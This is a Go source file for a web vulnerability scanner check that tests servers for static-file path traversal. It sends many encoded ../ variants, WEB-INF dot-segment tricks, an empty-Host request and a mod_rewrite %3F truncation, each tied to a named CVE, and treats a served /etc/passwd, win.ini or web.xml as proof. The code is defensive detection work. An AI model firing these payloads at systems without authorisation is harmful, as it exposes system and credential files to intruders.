package web

import (
	"context"
	"net/http"
	"path"
	"regexp"
	"slices"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(StaticTraversal{}) }

const ruleStaticTraversal = "http.static-traversal"

// staticClimbs are ways to write ../ that a static file handler may decode
// after checking the path, or not check at all: as written, encoded once
// (a slash, the dots, half the dots), encoded twice, and %%32%65 (Apache
// httpd 2.4.50's double decoding). {f} is the file, its slashes written the
// same way.
var staticClimbs = []struct{ name, up, slash, detour string }{
	{"plain", "../", "/", ""},
	// k climbs, a detour into a directory and out, then k+1 climbs (the
	// whole climb; up is empty): Node.js 8.5's path.normalize turns it into
	// an absolute path that a check for ".." passes (CVE-2017-14849).
	{"detour", "", "/", "../../../../yw/../../../../../"},
	{"encoded-slash", "..%2f", "%2f", ""},
	// Encoded slashes first, then the climb (Nexus Repository on Jetty,
	// CVE-2024-4956): the empty segments pass the check, the climb resolves
	// (no further than their number: as many as the climbs).
	{"encoded-slashes-first", "..%2F", "%2F", strings.Repeat("%2F", staticDepth)},
	// The same after a ".": Spring's functional web framework
	// (RouterFunctions.resources, before 6.1.13) decoded the path, cleaned
	// it counting each empty segment as a directory a ".." climbs out of,
	// so the path stayed inside, and opened the file as written, where the
	// empty segments are nothing (CVE-2024-38816); the "." keeps the
	// slashes from being stripped as leading ones, and the slash after it is
	// a separator, not an empty segment.
	{"dot-encoded-slashes-first", "..%2F", "%2F", "." + strings.Repeat("%2F", staticDepth+1)},
	{"encoded-dots", "%2e%2e/", "/", ""},
	{"half-encoded-dots", ".%2e/", "/", ""},
	// A carriage return between the dots, encoded: Nostromo's nhttpd
	// before 1.9.7 decodes the request, looks for "/../" in it (".\r." is
	// not ".."), then copies the request line dropping every \r, and the
	// path climbs (CVE-2019-16278).
	{"cr-dots", ".%0d./", "/", ""},
	{"double-encoded-slash", "..%252f", "%252f", ""},
	{"double-encoded-dots", "%%32%65%%32%65/", "/", ""},
	{"backslash", `..%5c`, `%5c`, ""},
	// Overlong UTF-8 dots, which a decoder that accepts them reads as "."
	// (GlassFish 4.1's admin console resources, CVE-2017-1000028).
	{"overlong-utf8-dots", "%c0%ae%c0%ae/", "/", ""},
	// UTF-8 characters whose low bytes spell .%u002e, sent as written:
	// Spring's static resource decoder keeps only the low bytes, and Jetty
	// resolves the result to .. (CVE-2025-41242). Java only; the file's
	// last letter is encoded, as Spring's matcher decodes only a path that
	// holds an escape.
	{truncatedUTF8, "阮严灵丰丰甲来/", "/", ""},
}

const truncatedUTF8 = "truncated-utf8"

// staticDefaults are directories servers commonly map to static files,
// tried after the site's own.
var staticDefaults = []string{"/static", "/public", "/assets"}

const (
	staticDepth       = 12 // GlassFish's /theme/META-INF/ needs nine
	maxStaticPrefixes = 4  // of the site's own directories, after the root
)

var staticPasswd = regexp.MustCompile(`root:[^:\r\n]*:0:0:`)

// gplText is the GPL version 3's heading, as Debian and Ubuntu install it
// in /usr/share/common-licenses/GPL-3 (/usr/share is a directory their
// Apache grants).
var gplText = regexp.MustCompile(`GNU GENERAL PUBLIC LICENSE\s+Version 3, 29 June 2007`)

// rewriteFiles are the files asked for through a rewrite: one under
// /usr/share, which Debian's and Ubuntu's Apache grant, and /etc/passwd.
var rewriteFiles = []struct {
	path string
	re   *regexp.Regexp
}{{"/usr/share/common-licenses/GPL-3", gplText}, {"/etc/passwd", staticPasswd}}

// etcEntry is a directory listing's link to one of /etc's files.
var etcEntry = regexp.MustCompile(`(?i)<a\s[^>]*href=["'][^"']*/(passwd|group|hosts)["']`)

// etcListing is the part of a directory listing that links passwd, group
// and hosts, the files every /etc holds, or nil.
func etcListing(body []byte) []byte {
	seen := map[string]bool{}
	var first []byte
	for _, m := range etcEntry.FindAllSubmatch(body, -1) {
		seen[strings.ToLower(string(m[1]))] = true
		if first == nil {
			first = m[0]
		}
	}
	if len(seen) < 3 {
		return nil
	}
	return first
}

// StaticTraversal requests a file every system has (/etc/passwd, win.ini)
// through the root, Apache's stock aliases (on Apache httpd), up to four
// directories the site serves files from, and the usual static directories
// the server doesn't answer 404 for, climbing out with ../ written the ways a
// handler may decode after checking the path: as written, encoded once and
// twice, and Apache's %%32%65. The paths are sent as written. The file's
// content in the answer is the finding. When the climb to /etc/passwd is
// refused (403), /etc/ is asked for the same way: a listing linking passwd,
// group and hosts is the finding too (serve before 6.4.9, CVE-2018-3712,
// refuses the files and lists any directory). On Apache httpd, each
// directory is also asked for /usr/share/common-licenses/GPL-3 and
// /etc/passwd followed by %3F, which mod_rewrite before 2.4.60 turned into
// a "?" cutting off the rule's suffix (CVE-2024-38475). This is the flaw of many static
// handlers' CVEs: Apache httpd 2.4.49 and 2.4.50 (CVE-2021-41773,
// CVE-2021-42013), aiohttp's follow_symlinks (CVE-2024-23334), uWSGI
// (CVE-2018-7490); see test/labs for which it finds.
type StaticTraversal struct{}

func (StaticTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "http.static-traversal",
		Name: "Static file path traversal",
		Description: "Requests /etc/passwd and win.ini through each directory the site serves files from (and the usual " +
			"static ones), climbing out with ../ as written, encoded and double-encoded: the file served is the finding.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"traversal"},
		Rules:         []string{ruleStaticTraversal},
	}
}

// apacheAliases are Apache httpd's stock aliases, which map outside the
// document root's restrictions: 2.4.49 and 2.4.50 climb out of them
// (CVE-2021-41773, CVE-2021-42013), though they answer 404 themselves.
var apacheAliases = []string{"/cgi-bin", "/icons"}

// htmlFile is a path naming an HTML file.
var htmlFile = regexp.MustCompile(`(?i)\.html?$`)

// staticPrefixes are the directories to climb out of: the root; Apache's
// aliases where the server is Apache httpd; those of the products the scan
// recognized (internal/endpoints: Grafana's plugins, Flink's logs), which
// nothing links to; the site's own (from its files); and the usual static
// ones the server doesn't answer 404 for.
func staticPrefixes(ctx context.Context, env *engine.Env) []string {
	out := []string{""}
	if stack.Of(env).Shows(stack.Server, "apache") {
		out = append(out, apacheAliases...)
	}
	// Directories the recognized products serve files from (the catalog).
	for _, d := range engine.Slice(env.KB, facts.ProductDirs) {
		if d = strings.TrimSuffix(d, "/"); !slices.Contains(out, d) {
			out = append(out, d)
		}
	}
	own := len(out)
	cands := aliasCandidates(env)
	// First, per top-level directory, the shallowest directory that holds
	// one of the site's static files itself (a handler serves from where
	// its files are: GlassFish's /theme/META-INF, not /theme), then the
	// rest in their order.
	byTop := map[string]string{}
	for _, c := range cands {
		// A static file, or a page served as a file (Streamlit's components:
		// an index.html in a frame).
		if path.Dir(c[1]) != c[0] || (!staticFile.MatchString(c[1]) && !htmlFile.MatchString(c[1])) {
			continue
		}
		top := "/" + strings.SplitN(strings.TrimPrefix(c[0], "/"), "/", 2)[0]
		if cur, ok := byTop[top]; !ok || strings.Count(c[0], "/") < strings.Count(cur, "/") {
			byTop[top] = c[0]
		}
	}
	var holders []string
	for _, d := range byTop {
		holders = append(holders, d)
	}
	slices.Sort(holders)
	for _, d := range holders {
		if len(out) < own+maxStaticPrefixes && !slices.Contains(out, d) {
			out = append(out, d)
		}
	}
	for _, c := range cands {
		if len(out) >= own+maxStaticPrefixes {
			break
		}
		if !slices.Contains(out, c[0]) {
			out = append(out, c[0])
		}
	}
	for _, d := range staticDefaults {
		if slices.Contains(out, d) {
			continue
		}
		ex, err := env.HTTP.Get(ctx, env.Target.Scheme+"://"+env.Target.Host+d+"/")
		if err != nil || ex.Response.StatusCode == http.StatusNotFound {
			continue
		}
		out = append(out, d)
	}
	return out
}

// webinfForms reach /WEB-INF/web.xml through a dot segment written so the
// container's WEB-INF protection doesn't see it, though the resource lookup
// resolves it (Jetty 9.4.37's %2e, CVE-2021-28164; %u002e and .%00 before
// 9.4.43, CVE-2021-34429).
var webinfForms = []struct{ name, path string }{
	{"webinf-encoded-dot", "/%2e/WEB-INF/web.xml"},
	{"webinf-unicode-dot", "/%u002e/WEB-INF/web.xml"},
	{"webinf-dot-null", "/.%00/WEB-INF/web.xml"},
}

var webXMLRoot = regexp.MustCompile(`<web-app[\s>]`)

// maxWebinfDirs bounds the site's directories tried with //../.
const maxWebinfDirs = 4

// webinf asks, on Java, for /WEB-INF/web.xml as written (refused) and
// through each disguised dot segment, then after each of the site's
// top-level directories and //../ (Gitblit's /resources//../, Jetty 9.2
// resolving the ../ against the empty segment, CVE-2022-31268): the
// deployment descriptor served that way is the finding.
func webinf(ctx context.Context, env *engine.Env, dirs []string) *finding.Finding {
	if !stack.Of(env).Shows(stack.Language, "java") {
		return nil
	}
	get := func(raw string) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.Scheme+"://"+env.Target.Host+"/", nil)
		if err != nil {
			return nil
		}
		req.URL.Opaque = raw
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	if plain := get("/WEB-INF/web.xml"); plain == nil || webXMLRoot.Match(plain.Body) {
		return nil // unreachable, or served anyway (another finding's)
	}
	forms := append([]struct{ name, path string }(nil), webinfForms...)
	n := 0
	for _, d := range dirs {
		if d == "" || strings.Count(d, "/") != 1 || n >= maxWebinfDirs {
			continue
		}
		n++
		forms = append(forms, struct{ name, path string }{"webinf-empty-segment", d + "//../WEB-INF/web.xml"})
	}
	for _, f := range forms {
		ex := get(f.path)
		if ex == nil || !webXMLRoot.Match(ex.Body) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = f.path
		ev.Highlight = string(webXMLRoot.Find(ex.Body))
		ev.Data = map[string]string{"technique": f.name, "directory": "/WEB-INF/",
			"shown": "the deployment descriptor, refused at /WEB-INF/web.xml, was served through " + f.path}
		return &finding.Finding{RuleID: ruleStaticTraversal, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: env.Target.Scheme + "://" + env.Target.Host + f.path, Method: http.MethodGet}, Evidence: ev}
	}
	return nil
}

// emptyHost asks for /etc/passwd with an empty Host header: a server in
// virtual host mode that opens <host>/<path> under its root opens
// /etc/passwd itself (mini_httpd before 1.30, CVE-2018-18778). The
// request is written by hand (Go's client won't send an empty Host).
func emptyHost(ctx context.Context, env *engine.Env) *finding.Finding {
	const raw = "/etc/passwd"
	hdr := "GET " + raw + " HTTP/1.1\r\nHost: \r\nUser-Agent: " + env.HTTP.UserAgent() +
		"\r\nAccept: */*\r\nConnection: close\r\n\r\n"
	u := *env.Target
	u.Path, u.RawPath, u.RawQuery = raw, "", ""
	req := &http.Request{Method: http.MethodGet, URL: &u, Proto: "HTTP/1.1", ProtoMajor: 1, ProtoMinor: 1,
		Header: http.Header{"Host": {""}}}
	ex, err := env.HTTP.SendRaw(ctx, env.Target, []byte(hdr), req)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	m := staticPasswd.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "GET /etc/passwd with an empty Host header"
	ev.Highlight = string(m)
	ev.Data = map[string]string{"technique": "empty-host", "file": "/etc/passwd",
		"shown": "/etc/passwd was served for a request whose Host header was empty: the server joined the empty host " +
			"name to the path and opened the absolute path"}
	return &finding.Finding{RuleID: ruleStaticTraversal, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u.String(), Method: http.MethodGet, Parameter: "Host", ParameterIn: "header"}, Evidence: ev}
}

// listing asks for raw, sent as written, and returns the answer when it's
// a listing of /etc.
func listing(ctx context.Context, env *engine.Env, raw string) *httpx.Exchange {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.Scheme+"://"+env.Target.Host+"/", nil)
	if err != nil {
		return nil
	}
	req.URL.Opaque = raw
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || etcListing(ex.Body) == nil {
		return nil
	}
	return ex
}

// rewriteTruncation asks each of the site's directories (on Apache httpd)
// for a file's absolute path, then "%3F": mod_rewrite before 2.4.60 put
// a back-reference's %3F in the substitution as "?", cutting off what the
// rule appends, and took a substitution starting with it as a filesystem
// path (CVE-2024-38475: "/html/(.*)" -> "/$1.html" serves
// /usr/share/... for /html/usr/share/...%3F). The same path without the
// %3F must not serve the file: the truncation is what reaches it.
func rewriteTruncation(ctx context.Context, env *engine.Env, prefixes []string) *finding.Finding {
	if !stack.Of(env).Shows(stack.Server, "apache") {
		return nil
	}
	get := func(raw string) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.Scheme+"://"+env.Target.Host+"/", nil)
		if err != nil {
			return nil
		}
		req.URL.Opaque = raw
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	for _, prefix := range prefixes {
		if prefix == "" || slices.Contains(apacheAliases, prefix) {
			continue
		}
		for _, f := range rewriteFiles {
			raw := prefix + f.path + "%3F"
			ex := get(raw)
			if ex == nil || ex.Response.StatusCode != http.StatusOK {
				continue
			}
			m := f.re.Find(ex.Body)
			if m == nil {
				continue
			}
			if ctl := get(prefix + f.path); ctl == nil || f.re.Match(ctl.Body) {
				continue // served without the truncation too: another flaw, or the site's own copy
			}
			ev := ex.Evidence()
			ev.Payload = raw
			ev.Highlight = strings.TrimSpace(string(m))
			ev.Data = map[string]string{"technique": "rewrite-truncation", "directory": prefix + "/",
				"cve": "CVE-2024-38474 and CVE-2024-38475 (Apache httpd before 2.4.60: mod_rewrite)",
				"shown": f.path + " was served through " + prefix + "/ with a %3F after it, which cut off what the rewrite " +
					"rule appends; without the %3F it isn't"}
			return &finding.Finding{RuleID: ruleStaticTraversal, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: env.Target.Scheme + "://" + env.Target.Host + raw, Method: http.MethodGet},
				Evidence: ev}
		}
	}
	return nil
}

func (StaticTraversal) Run(ctx context.Context, env *engine.Env) error {
	prefixes := staticPrefixes(ctx, env)
	if f := webinf(ctx, env, prefixes); f != nil {
		env.Emit(*f)
		return nil
	}
	java := stack.Of(env).Shows(stack.Language, "java")
	if f := emptyHost(ctx, env); f != nil {
		env.Emit(*f)
		return nil
	}
	if f := rewriteTruncation(ctx, env, prefixes); f != nil {
		env.Emit(*f)
		return nil
	}
	for _, prefix := range prefixes {
		for _, c := range staticClimbs {
			if err := ctx.Err(); err != nil {
				return err
			}
			if c.name == truncatedUTF8 && !java {
				continue
			}
			for _, t := range []struct {
				file string
				re   *regexp.Regexp
			}{{"etc" + c.slash + "passwd", staticPasswd}, {"windows" + c.slash + "win.ini", inject.WinINI}} {
				if t.re == inject.WinINI && c.name != "plain" && c.name != "encoded-slash" && c.name != "backslash" {
					continue // Windows: the forms its servers have shown
				}
				file := t.file
				if c.name == truncatedUTF8 {
					file = "etc/passw%64"
				}
				raw := prefix + "/" + c.detour + strings.Repeat(c.up, staticDepth) + file
				req, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.Scheme+"://"+env.Target.Host+"/", nil)
				if err != nil {
					return nil
				}
				req.URL.Opaque = raw // sent as written
				// As a browser sends it: some routers answer nothing that didn't
				// come from their own pages (TP-Link's TL-WR841N).
				req.Header.Set("Referer", env.Target.Scheme+"://"+env.Target.Host+"/")
				ex, err := env.HTTP.Do(req)
				if err != nil {
					continue
				}
				m := t.re.Find(ex.Body)
				confidence := finding.ConfidenceCertain
				shown := ""
				if m == nil && t.re == staticPasswd && ex.Response.StatusCode == http.StatusForbidden {
					dir := prefix + "/" + c.detour + strings.Repeat(c.up, staticDepth) + "etc" + c.slash
					if lx := listing(ctx, env, dir); lx != nil {
						ex, raw, m = lx, dir, etcListing(lx.Body)
						confidence = finding.ConfidenceFirm
						shown = "/etc/passwd was refused (403) through the climb, and /etc/ was listed: its passwd, group and hosts"
					}
				}
				if m == nil {
					continue
				}
				ev := ex.Evidence()
				ev.Payload = raw
				ev.Highlight = strings.TrimSpace(string(m))
				ev.Data = map[string]string{"technique": c.name, "directory": prefix + "/"}
				if shown != "" {
					ev.Data["shown"] = shown
				}
				env.Emit(finding.Finding{RuleID: ruleStaticTraversal, Confidence: confidence,
					Location: finding.Location{URL: env.Target.Scheme + "://" + env.Target.Host + raw, Method: http.MethodGet},
					Evidence: ev})
				return nil
			}
		}
	}
	return nil
}
